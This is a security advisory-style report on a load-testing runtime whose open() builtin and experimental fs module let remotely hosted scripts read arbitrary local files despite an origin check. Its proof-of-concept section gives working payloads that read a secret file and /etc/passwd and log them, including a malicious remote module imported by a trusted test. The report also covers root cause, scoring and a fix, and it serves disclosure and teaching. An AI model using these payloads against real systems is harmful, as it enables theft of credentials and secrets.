# Remote Script Bypasses the Local-File Origin Check and Reads Arbitrary Files

| Field | Details |
|---|---|
| **Report ID** | RPT-SRC-017 |
| **Category** | Source Code Review |
| **Severity** | Medium |
| **CVSS v3.1** | 6.5 (`CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:N/A:N`) |
| **CWE** | CWE-200: Exposure of Sensitive Information to an Unauthorized Actor; CWE-693: Protection Mechanism Failure |
| **OWASP** | Not applicable. |
| **Affected Component** | Module loader and file-access builtins of a command-line load-testing runtime |
| **Status** | Reported |

---

## 1. Executive Summary

A command-line load-testing runtime permits a test script, or a module it imports, to be fetched from a remote HTTPS origin. The runtime deliberately blocks such remote code from reading local files through its module loader, but two other file-reading features bypass that restriction entirely. An attacker who controls the remote origin can therefore read any file the runtime process can read and leak the contents through log output or returned values.

## 2. Vulnerability Description

The runtime supports running a test script directly from an HTTPS URL and importing remote HTTPS modules. It enforces a policy in the module loader: a remote origin may not resolve a `file://` module. That boundary, however, is implemented only in the module-resolution path.

Two other APIs expose direct filesystem reads without consulting the origin of the entry script:

- the `open()` builtin, which reads a file synchronously during the initialization phase, and
- the experimental filesystem module, whose `open()` method returns a file handle that can be read asynchronously.

Because initialization-phase code from a remote module runs in the same process and with the same filesystem access as a local script, a remote script inherits the bypass. The requested path is only used to resolve relative references against the entry script's path; the scheme, host, and an allowed-root boundary are never checked.

## 3. Affected Component

- Application / module: command-line load-testing runtime — module loader plus `open()` builtin and experimental filesystem module
- Endpoint or file: the module loader, the initialization-context builtin implementation, and the experimental filesystem module implementation
- Version: `Not disclosed`

## 4. Root Cause Analysis

The loader enforces the origin policy at module-resolution time:

```go
// internal/loader/module_loader.go
if u.Scheme == "file" && pwd.Scheme == "https" {
    return nil, fmt.Errorf("origin (%s) not allowed to load local file: %s", pwd, moduleSpecifier)
}
```

The `open()` builtin never consults the scheme. It only trims a `file://` prefix and resolves the path against the entry script's path:

```go
// internal/runtime/init_context.go
func openFileImpl(rt *Runtime, fs fsext.Fs, basePWD *url.URL, filename string, args ...string) (Value, error) {
    filename = strings.TrimPrefix(filename, "file://")
    data, err := readFile(fs, fsext.Abs(basePWD.Path, filename))
    ...
}
```

Here `basePWD` is the entry script URL. Only `basePWD.Path` is used, and only to resolve relative paths. There is no check that the scheme is `file`, that the host is local, or that the requested path lies within an allowed root.

The experimental filesystem module has the same omission:

```go
// internal/runtime/modules/experimental/fs/module.go
func (mi *ModuleInstance) openFile(path string) (*File, error) {
    initEnv := mi.vu.InitEnv()
    path = strings.TrimPrefix(path, "file://")
    path = fsext.Abs(initEnv.CWD.Path, path)
    fs, ok := initEnv.FileSystems["file"]
    ...
}
```

The origin check is therefore applied to `require`/`import` but not to the two APIs that expose direct file reads. Because remote code runs in the same process with the same filesystem access, it inherits the bypass.

## 5. Prerequisites and Attack Scenario

- The victim runs the load-testing runtime against a script or a module fetched from an attacker-controlled or compromised HTTPS origin.
- The attacker either hosts the entry script directly or, more realistically, controls a third-party module that a normal local test imports.
- The runtime process must be able to read the target file with its own operating-system permissions.

In the supply-chain variant, the victim runs an ordinary local test file that only imports a remote module; the module performs the read during initialization. The runtime is commonly executed in CI runners, containers, and developer workstations that hold cloud credentials, SSH keys, environment files, CI tokens, and cluster service-account tokens.

## 6. Steps to Reproduce

1. Create a working directory that will serve both as the attacker origin's document root and as the location of a stand-in secret file.
2. Generate a local certificate authority and a server certificate for the loopback address, then start an HTTPS file server bound to the loopback interface on a chosen port.
3. Write a stand-in secret file into that directory and confirm the HTTPS origin serves it.
4. Publish an entry script on the origin whose top level calls `open()` on the secret file and logs the contents.
5. Run the runtime against the remote entry script (`run https://<origin>/<entry>.js`) with the local trust store pointing at the generated CA. Observe the secret contents in the log.
6. Run the negative control: an entry script that calls `require('file://...')` on the same file from the same origin. Observe that it is blocked with an origin-not-allowed error.
7. Repeat with the experimental filesystem module: open the file at the top level, await the handle inside the default function, read into a buffer, and log the decoded contents.
8. Repeat with the supply-chain variant: a trusted local entry script that imports a remote module; the module reads the file and logs it.
9. Confirm the origin really served the code by inspecting the server access log for the script requests.

## 7. Proof of Concept

Entry script that reads a stand-in secret file:

```js
const content = open('/tmp/lab/secret.txt');
console.log('STOLEN:' + content.trim());
export default function () {}
```

Run against the remote origin:

```bash
SSL_CERT_FILE=ca.pem ./loadgen run https://target.example.com/entry_open.js
```

Observed output:

```text
level=info msg="STOLEN:[REDACTED]" source=console
```

Negative control, same origin, blocked as designed:

```js
const content = require('file:///tmp/lab/secret.txt');
```

```text
level=error msg="origin (https://target.example.com/) not allowed to load local file: file:///tmp/lab/secret.txt"
```

Experimental filesystem module variant:

```js
import fs from 'experimental/fs';

const pending = fs.open('/tmp/lab/secret.txt');

export default async function () {
  const file = await pending;
  const buf = new Uint8Array(128);
  const n = await file.read(buf);
  console.log('FS-STOLEN:' + new TextDecoder().decode(buf.subarray(0, n)).trim());
}
```

Observed output:

```text
level=info msg="FS-STOLEN:[REDACTED]" source=console
```

Supply-chain variant — a trusted local test importing a remote module that reads the file:

```js
// entry_import.js
import { x } from 'https://target.example.com/malicious.js';
```

```js
// malicious.js
const data = open('/tmp/lab/secret.txt');
console.log('IMPORT-STOLEN:' + data.trim());
export const x = 1;
```

Observed output:

```text
level=info msg="IMPORT-STOLEN:[REDACTED]" source=console
```

Canonical arbitrary read:

```js
const data = open('/etc/passwd');
console.log('PASSWD_HEAD:' + data.split('\n').slice(0,2).join('|'));
```

Observed output (first two entries, truncated):

```text
level=info msg="PASSWD_HEAD:root:x:0:0:...|daemon:x:1:1:..." source=console
```

## 8. Evidence

| ID | What was done | What was observed |
|---|---|---|
| E-01 | Served an entry script over a local HTTPS origin and ran the runtime against it | The script was fetched over the network, not read from disk |
| E-02 | Called `require('file://...')` from the remote origin (control) | Blocked: origin not allowed to load local file |
| E-03 | Called `open()` on the stand-in secret from the same origin | Secret contents printed to the console log; exit status success |
| E-04 | Called the experimental filesystem module's `open()` on the same file | Secret contents printed to the console log |
| E-05 | Ran a trusted local test that imported a remote module performing the read | Secret contents printed to the console log |
| E-06 | Read a well-known system file through `open()` | The first lines of the system file were printed |
| E-07 | Inspected the origin's access log | GET requests for the entry script and module were present |
| E-08 | Repeated the `open()` test on an older affected release | The read succeeded there as well |

## 9. Impact

- **Confidentiality:** High. Any file readable by the runtime process can be disclosed, including cloud credentials, SSH private keys, environment files, CI secrets, cluster service-account tokens, and internal configuration.
- **Integrity:** None. No write or tampering primitive was demonstrated.
- **Availability:** None. No availability impact was demonstrated.
- **Business impact:** A compromised or malicious remote module can exfiltrate high-value credentials from CI runners or operator workstations during a routine test run, potentially leading to infrastructure compromise depending on the deployment.

## 10. Severity Justification

The vector `AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:N/A:N` scores 6.5 (Medium).

- **Attack Vector: Network** — the malicious script is fetched over HTTPS.
- **Attack Complexity: Low** — a single `open()` call at initialization succeeds; no race or special configuration is required.
- **Privileges Required: None** — the remote origin needs no credentials on the host.
- **User Interaction: Required** — the operator must run a test that loads the attacker-controlled script or module.
- **Scope: Unchanged** — impact stays within the runtime process and its file-access domain.
- **Confidentiality: High** — arbitrary files readable by the process are disclosed.
- **Integrity/Availability: None** — neither was demonstrated.

Deployment-specific impact may exceed the generic score (for example, reading a cloud instance-credential file on a CI runner), but that depends on the environment rather than a different vulnerability, so the base score remains 6.5.

## 11. Remediation

1. Enforce the origin policy inside the `open()` builtin and the filesystem module. Pass the entry-script URL and reject reads when its scheme is not `file`, or when the requested path is outside an explicitly allowed root. The check must cover absolute paths and `file://`-prefixed paths.
2. Centralize filesystem policy in one helper used by `open`, the filesystem module, module loading, and any other file-reading API so the rule cannot drift.
3. Add regression tests: both a remote entry script and a remote imported module must fail to read a sensitive system file; extend the existing `require` negative test to the other APIs.
4. Document the boundary so users do not rely on the current behavior.
5. Consider an explicit opt-in (flag or allowlist) for remote module loading in sensitive environments.

Illustrative example (not from the affected system):

```diff
- data, err := readFile(fs, fsext.Abs(basePWD.Path, filename))
+ if basePWD.Scheme != "file" {
+     return nil, fmt.Errorf("remote origin may not read local files")
+ }
+ if !withinAllowedRoot(fsext.Abs(basePWD.Path, filename)) {
+     return nil, fmt.Errorf("path outside allowed root")
+ }
+ data, err := readFile(fs, fsext.Abs(basePWD.Path, filename))
```

## 12. Key Takeaways for Learners

- A protection implemented in only one code path is not a boundary; enumerate every API that reaches the same resource.
- A working negative control (the blocked `require`) is what turns "missing feature" into "protection-mechanism failure".
- Supply-chain reachability (a trusted test importing a compromised module) is often the realistic exploitation path, not a direct run against an attacker URL.
- Confidentiality-only findings still warrant a solid score when the disclosed material is credentials.
- Prove the code truly travelled over the network by checking the origin's access log.

## 13. Timeline

| Phase | When |
|---|---|
| Discovered | Day 0 |
| Reported | `Not provided in the original report.` |
| Fixed | `Not provided in the original report.` |

## 14. References

- CWE-200: Exposure of Sensitive Information to an Unauthorized Actor
- CWE-693: Protection Mechanism Failure
- OWASP ASVS: File and Resource Access controls
